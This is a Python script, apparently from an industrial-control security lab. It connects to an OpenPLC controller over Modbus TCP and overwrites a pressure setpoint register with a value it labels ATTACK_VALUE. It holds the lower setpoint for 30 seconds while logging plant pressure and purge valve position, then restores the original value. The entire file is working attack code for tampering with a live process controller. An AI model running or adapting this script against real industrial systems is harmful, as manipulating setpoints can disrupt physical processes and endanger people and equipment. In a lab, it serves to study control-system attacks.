#!/usr/bin/env python3
"""
setpoint_hold_test.py — Hold HR 1026 at a new value for 30 seconds.
Monitors pressure and valve response during the hold.
WARNING: Lab use only. Modifies live PLC setpoint.
"""
from pymodbus.client import ModbusTcpClient
import time

PLC_IP = "192.168.95.2"
ADDR = 1026          # writable setpoint (confirmed via verify_setpoints.py)
ATTACK_VALUE = 45000  # ~2197 kPa (down from ~2700 kPa)
HOLD_SECONDS = 30

client = ModbusTcpClient(PLC_IP, port=502)
client.connect()

original = client.read_holding_registers(address=ADDR, count=1, slave=1).registers[0]
original_kpa = original / 65535 * 3200
print(f"[+] HR {ADDR} original: {original} (~{original_kpa:.0f} kPa)")

attack_kpa = ATTACK_VALUE / 65535 * 3200
print(f"[+] Writing {ATTACK_VALUE} (~{attack_kpa:.0f} kPa)")
client.write_register(address=ADDR, value=ATTACK_VALUE, slave=1)

print(f"[+] Holding for {HOLD_SECONDS}s — watch OpenPLC monitoring pressure + purge valve")
for i in range(HOLD_SECONDS):
    pressure = client.read_input_registers(address=108, count=1, slave=1).registers[0]
    purge_valve = client.read_input_registers(address=104, count=1, slave=1).registers[0]
    p_kpa = pressure / 65535 * 3200
    v_pct = purge_valve / 65535 * 100
    print(f"  t={i+1:>2}s  Pressure: {p_kpa:>7.1f} kPa  PurgeValve: {v_pct:>5.1f}%")
    time.sleep(1)

print(f"\n[+] Restoring original: {original} (~{original_kpa:.0f} kPa)")
client.write_register(address=ADDR, value=original, slave=1)

time.sleep(2)
check = client.read_holding_registers(address=ADDR, count=1, slave=1).registers[0]
print(f"[+] Restored: {check}")

client.close()
print("[+] Done.")
